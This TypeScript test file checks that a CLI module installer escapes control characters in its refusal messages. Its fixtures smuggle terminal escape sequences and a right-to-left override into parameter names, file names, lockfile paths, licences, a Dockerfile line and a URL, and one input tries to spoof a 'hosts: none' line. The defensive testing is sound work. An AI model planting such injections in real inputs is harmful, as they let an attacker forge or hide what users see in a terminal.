// a licence, a Dockerfile's line, a URL — and the CLI prints it. Each is shown with every invisible or control
// character as its `\u` escape, as the summary is, so none can write a terminal escape (the modules-install fix's
// leftovers: a security fix; `\u001b[2J` clears the screen, `\u001b[3A` moves the cursor up three lines). Each
// expected message is written with its escapes as text, so a raw escape in the refusal fails the comparison.
describe("a refusal shows a module's text with its escapes (the modules-install fix's leftovers)", () => {
  const ARCHIVE = Buffer.from('fixture release archive\n'.repeat(100));
  let run: Run;
  beforeEach(async () => {
    run = await home();
  });

  it("escapes a manifest's key in the manifest's own refusal: a parameter name", async () => {
    const manifest = toolModuleManifest();
    (manifest['tools'] as Record<string, unknown>[])[0] = {
      ...(manifest['tools'] as Record<string, unknown>[])[0],
      parameters: { type: 'object', properties: { 'q\u001b[3A\r hosts: none\u001b[K': { type: 'string' } } },
    };
    await expect(installModule(props(run, await jsModule(manifest)))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ module fixture_tool: tools[0].parameters.properties.q\\u001b[3A\\u000d hosts: none\\u001b[K: is not a parameter name (^[a-z][a-z0-9_]{0,31}$)',
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it("escapes JSON's own excerpt of a module.json that does not parse", async () => {
    const source = await jsModule();
    await writeFile(join(source, 'module.json'), '\u001b[2J');
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ ${join(source, 'module.json')} does not read as JSON: Unexpected token '\\u001b', "\\u001b[2J" is not valid JSON`,
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it("escapes a file's name in the module directory", async () => {
    const source = await jsModule();
    await writeFile(join(source, 'x\u001b[2J'), 'x');
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused("✗ module fixture_tool: x\\u001b[2J is in its directory and not in its manifest's files"),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it("escapes a lockfile's package path", async () => {
    const lock = JSON.stringify({ lockfileVersion: 3, packages: { '': {}, 'node_modules/\u001b[2J': {} } });
    const source = await jsModule(toolModuleManifest(), { 'index.mjs': ENTRY, 'package-lock.json': lock });
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ module fixture_tool: the package node_modules/\\u001b[2J has no integrity hash in package-lock.json',
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it("escapes a package.json's licence, a direction override JSON.stringify leaves as it is", async () => {
    const source = await jsModule(toolModuleManifest({ dependencies: DEPENDENCY_X }), {
      'index.mjs': ENTRY,
      'package-lock.json': LOCK_X,
      'node_modules/x/package.json': JSON.stringify({ name: 'x', license: 'MIT\u202e' }),
    });
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ module fixture_tool: node_modules/x/package.json says its licence is "MIT\\u202e", and module.json says MIT',
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('escapes a licence off the allowlist', async () => {
    const licence = { id: 'MIT\u001b[2J', url: 'https://example.test/LICENSE', read: '2026-10-01' };
    await expect(installModule(props(run, await jsModule(toolModuleManifest({ licence }))))).rejects.toStrictEqual(
      new InstallRefused(`${OFF_ALLOWLIST}: the module fixture_tool: MIT\\u001b[2J`),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it("escapes a Dockerfile's line", async () => {
    const s = await plugin(ARCHIVE, {}, `${PLUGIN_DOCKERFILE}EVIL\u001b[2J\n`);
    await expect(installModule(props(run, s.source, { archive: s.archivePath }))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ command plugin fixture_cli: its Dockerfile is refused: its instruction "EVIL\\u001b[2J" is not one a command plugin may use (ARG, FROM, COPY, RUN, ENV, WORKDIR, USER, LABEL)',
      ),
    );
    expect(await recorded(run)).toEqual(homeChecked(run));
  });

  it('refuses a URL holding a control character at parse, naming it escaped: the archive to download is printed as it is', async () => {
    const base = pluginManifest();
    const ex = base['executable'] as Record<string, unknown>;
    const archives = ex['archives'] as Record<string, Record<string, unknown>>;
    const s = await plugin(ARCHIVE, {
      executable: {
        ...ex,
        archives: { ...archives, aarch64: { ...archives['aarch64'], url: 'https://example.test/cli\u001b[2J.tar' } },
      },
    });
    await expect(installModule(props(run, s.source))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ module fixture_cli: executable.archives.aarch64.url: holds an invisible or direction-changing character (\\u001b)',
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });
});
